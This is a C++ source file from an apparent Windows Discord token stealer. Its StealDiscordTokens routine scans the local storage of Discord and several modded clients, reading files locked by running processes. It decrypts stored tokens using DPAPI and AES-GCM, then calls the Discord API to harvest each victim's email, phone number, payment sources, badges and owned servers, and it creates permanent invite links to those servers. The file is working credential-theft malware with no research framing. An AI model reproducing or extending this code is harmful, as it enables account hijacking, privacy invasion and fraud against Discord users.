#include "dtoken.h"
#include "../net/http.h"
#include "../utils/str.h"
#include "../utils/crypto.h"
#include "fhandle.h"
#include <windows.h>
#include <dpapi.h>
#include <bcrypt.h>
#include <filesystem>
#include <fstream>
#include <unordered_set>

#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "bcrypt.lib")

namespace fs = std::filesystem;

static std::string GetAppData() {
    wchar_t b[MAX_PATH];
    DWORD n = GetEnvironmentVariableW(L"APPDATA", b, MAX_PATH);
    if (!n || n >= MAX_PATH) return {};
    return WideToUtf8(std::wstring(b, n));
}

static bool IsTok(char c) {
    return (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
           (c >= '0' && c <= '9') || c == '_' || c == '-';
}

static void ScanPlain(const std::string& c, std::vector<std::string>& out) {
    size_t n = c.size();
    size_t i = 0;
    while (i < n) {
        if (i + 4 <= n && c.compare(i, 4, "mfa.") == 0) {
            size_t j = i + 4;
            while (j < n && IsTok(c[j])) j++;
            if (j - (i + 4) >= 80) out.push_back(c.substr(i, j - i));
            i = j;
            continue;
        }
        if (!IsTok(c[i])) {
            i++;
            continue;
        }
        size_t a = i;
        while (i < n && IsTok(c[i])) i++;
        bool done = false;
        if (i - a >= 24 && i < n && c[i] == '.') {
            size_t b = i + 1;
            size_t j = b;
            while (j < n && IsTok(c[j])) j++;
            if (j - b >= 6 && j < n && c[j] == '.') {
                size_t d = j + 1;
                size_t k = d;
                while (k < n && IsTok(c[k])) k++;
                if (k - d >= 27) {
                    out.push_back(c.substr(a, k - a));
                    i = k;
                    done = true;
                }
            }
        }
        if (!done && i == a) i++;
    }
}

static void ScanEnc(const std::string& c, const std::vector<uint8_t>& mk,
                    std::vector<std::string>& out) {
    const std::string mark = "dQw4w9WgXcQ:";
    size_t n = c.size();
    size_t p = 0;
    while ((p = c.find(mark, p)) != std::string::npos) {
        size_t s = p + mark.size();
        size_t q = s;
        while (q < n && (IsTok(c[q]) || c[q] == '+' || c[q] == '/' || c[q] == '=')) q++;
        if (q > s) {
            std::vector<uint8_t> b = B64Decode(c.substr(s, q - s));
            if (b.size() >= 31 && b[0] == 'v' && b[1] == '1' && b[2] == '0') {
                std::string plain;
                if (AesGcmDecrypt(mk, b, plain))
                    out.push_back(plain);
            }
        }
        p = (q > s) ? q : s + 1;
    }
}

static void ScanLevel(const std::string& dir, const std::vector<uint8_t>* mk,
                      const std::vector<DWORD>& pids, std::vector<std::string>& out) {
    std::error_code ec;
    fs::directory_iterator it(dir, ec);
    if (ec) return;
    for (auto& e : it) {
        std::error_code ec2;
        if (!e.is_regular_file(ec2) || ec2) continue;
        std::string ext = e.path().extension().string();
        if (ext != ".ldb" && ext != ".log") continue;
        std::error_code ec3;
        auto sz = fs::file_size(e.path(), ec3);
        if (ec3 || sz > 64 * 1024 * 1024) continue;
        std::string c;
        bool have = false;
        std::ifstream f(e.path(), std::ios::binary);
        if (f) {
            c.assign((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
            have = true;
        } else if (!pids.empty()) {
            std::vector<uint8_t> buf;
            if (ReadLockedFile(pids, e.path().string(), buf)) {
                c.assign(buf.begin(), buf.end());
                have = true;
            }
        }
        if (!have) continue;
        ScanPlain(c, out);
        if (mk) ScanEnc(c, *mk, out);
    }
}

static std::string JStr(const std::string& b, const std::string& key) {
    std::string k = "\"" + key + "\"";
    size_t p = b.find(k);
    if (p == std::string::npos) return {};
    p = b.find(':', p + k.size());
    if (p == std::string::npos) return {};
    p++;
    while (p < b.size() && (b[p] == ' ' || b[p] == '\t')) p++;
    if (p >= b.size() || b[p] != '"') return {};
    size_t q = b.find('"', p + 1);
    if (q == std::string::npos) return {};
    return b.substr(p + 1, q - p - 1);
}

static long JInt(const std::string& b, const std::string& key) {
    std::string k = "\"" + key + "\"";
    size_t p = b.find(k);
    if (p == std::string::npos) return 0;
    p = b.find(':', p + k.size());
    if (p == std::string::npos) return 0;
    p++;
    while (p < b.size() && (b[p] == ' ' || b[p] == '\t')) p++;
    long v = 0;
    bool any = false;
    while (p < b.size() && b[p] >= '0' && b[p] <= '9') {
        v = v * 10 + (b[p] - '0');
        any = true;
        p++;
    }
    return any ? v : 0;
}

static bool JBool(const std::string& b, const std::string& key) {
    std::string k = "\"" + key + "\"";
    size_t p = b.find(k);
    if (p == std::string::npos) return false;
    p = b.find(':', p + k.size());
    if (p == std::string::npos) return false;
    p++;
    while (p < b.size() && (b[p] == ' ' || b[p] == '\t')) p++;
    return b.compare(p, 4, "true") == 0;
}

static std::vector<std::string> SplitObjs(const std::string& arr) {
    std::vector<std::string> o;
    size_t n = arr.size();
    size_t i = 0;
    while (i < n) {
        if (arr[i] != '{') {
            i++;
            continue;
        }
        size_t s = i;
        int depth = 0;
        bool str = false;
        bool esc = false;
        while (i < n) {
            char c = arr[i];
            if (str) {
                if (esc) esc = false;
                else if (c == '\\') esc = true;
                else if (c == '"') str = false;
            } else {
                if (c == '"') str = true;
                else if (c == '{') depth++;
                else if (c == '}') {
                    depth--;
                    if (depth == 0) {
                        i++;
                        break;
                    }
                }
            }
            i++;
        }
        o.push_back(arr.substr(s, i - s));
    }
    return o;
}

static std::string FetchInvite(const std::string& tok, const std::string& gid) {
    std::wstring wgid(gid.begin(), gid.end());
    std::string ch;
    if (!HttpGetAuth(L"https://discord.com/api/v9/guilds/" + wgid + L"/channels", tok, ch))
        return {};
    std::string cid;
    for (auto& o : SplitObjs(ch)) {
        if (JInt(o, "type") == 0) {
            cid = JStr(o, "id");
            break;
        }
    }
    if (cid.empty()) return {};
    std::wstring wcid(cid.begin(), cid.end());
    std::string body;
    if (!HttpPostJsonAuth(L"https://discord.com/api/v9/channels/" + wcid + L"/invites",
                          tok, "{\"max_age\":0,\"max_uses\":0,\"unique\":true}", body))
        return {};
    std::string code = JStr(body, "code");
    if (code.empty()) return {};
    return "discord.gg/" + code;
}

static std::string FetchGuilds(const std::string& tok) {
    std::string body;
    if (!HttpGetAuth(L"https://discord.com/api/v9/users/@me/guilds", tok, body)) return "None";
    std::string o;
    int done = 0;
    for (auto& g : SplitObjs(body)) {
        if (!JBool(g, "owner")) continue;
        if (done >= 3) break;
        std::string gid = JStr(g, "id");
        std::string name = JStr(g, "name");
        if (gid.empty()) continue;
        std::wstring wgid(gid.begin(), gid.end());
        std::string det;
        long members = 0;
        if (HttpGetAuth(L"https://discord.com/api/v9/guilds/" + wgid + L"?with_counts=true",
                        tok, det))
            members = JInt(det, "approximate_member_count");
        std::string inv = FetchInvite(tok, gid);
        if (!o.empty()) o += "\n";
        o += "\xF0\x9F\x91\x91" " Owner | " + name + " - Members: "
           + std::to_string(members) + " - " + (inv.empty() ? "No Invite" : inv);
        done++;
    }
    return o.empty() ? "No HQ Guilds" : o;
}

static std::string Badges(unsigned flags) {
    const char* names[] = {
        "Staff", "Partner", "HypeSquad Events", "Bug Hunter L1", nullptr, nullptr,
        "HypeSquad Bravery", "HypeSquad Brilliance", "HypeSquad Balance",
        "Early Supporter", nullptr, nullptr, nullptr, nullptr, "Bug Hunter L2",
        nullptr, nullptr, "Active Developer", "Certified Mod"
    };
    std::string o;
    for (unsigned i = 0; i < 19; i++) {
        if (names[i] && (flags & (1u << i))) {
            if (!o.empty()) o += ", ";
            o += names[i];
        }
    }
    return o.empty() ? "None" : o;
}

static bool Enrich(const std::string& tok, DiscordHit& h) {
    std::string body;
    if (!HttpGetAuth(L"https://discord.com/api/v9/users/@me", tok, body)) return false;
    std::string user = JStr(body, "username");
    if (user.empty()) return false;
    h.username = user;
    h.id = JStr(body, "id");
    h.avatar = JStr(body, "avatar");
    h.email = JStr(body, "email");
    if (h.email.empty()) h.email = "N/A";
    h.phone = JStr(body, "phone");
    if (h.phone.empty()) h.phone = "None";
    long pt = JInt(body, "premium_type");
    h.nitro = (pt == 1) ? "Nitro Classic" : (pt == 2) ? "Nitro"
              : (pt == 3) ? "Nitro Basic" : "None";
    h.badges = Badges((unsigned)JInt(body, "public_flags"));
    h.billing = "None";
    std::string bb;
    if (HttpGetAuth(L"https://discord.com/api/v9/users/@me/billing/payment-sources", tok, bb)
        && bb != "[]") {
        int n = 0;
        size_t p = 0;
        while ((p = bb.find("\"id\"", p)) != std::string::npos) {
            n++;
            p += 4;
        }
        if (n > 0) h.billing = std::to_string(n) + " payment source(s)";
    }
    h.guilds = FetchGuilds(tok);
    h.token = tok;
    return true;
}

std::string DiscordAvatarUrl(const DiscordHit& h) {
    if (h.avatar.empty() || h.id.empty())
        return "https://cdn.discordapp.com/embed/avatars/0.png";
    std::string ext = (h.avatar.rfind("a_", 0) == 0) ? "gif" : "png";
    return "https://cdn.discordapp.com/avatars/" + h.id + "/" + h.avatar + "." + ext
         + "?size=128";
}

std::vector<DiscordHit> StealDiscordTokens() {
    std::vector<DiscordHit> out;
    std::string appdata = GetAppData();
    if (appdata.empty()) return out;
    const char* clients[][2] = {
        {"Discord", "discord"},
        {"Discord Canary", "discordcanary"},
        {"Discord PTB", "discordptb"},
        {"Discord Dev", "discorddevelopment"},
        {"Lightcord", "lightcord"},
        {"Vesktop", "vesktop"},
        {"Vencord", "vencord"},
        {"Nightcord", "nightcord"},
        {"ArmCord", "ArmCord"}
    };
    std::unordered_set<std::string> seen;
    for (auto& cl : clients) {
        std::string dir = appdata + "\\" + cl[1];
        std::vector<uint8_t> mk;
        bool hasMk = DpapiMasterKey(dir, mk);
        std::vector<DWORD> pids;
        TokenPids(cl[1], pids);
        std::vector<std::string> cands;
        ScanLevel(dir + "\\Local Storage\\leveldb", hasMk ? &mk : nullptr, pids, cands);
        for (auto& t : cands) {
            if (!seen.insert(t).second) continue;
            DiscordHit h;
            h.client = cl[0];
            if (Enrich(t, h)) out.push_back(h);
        }
    }
    return out;
}
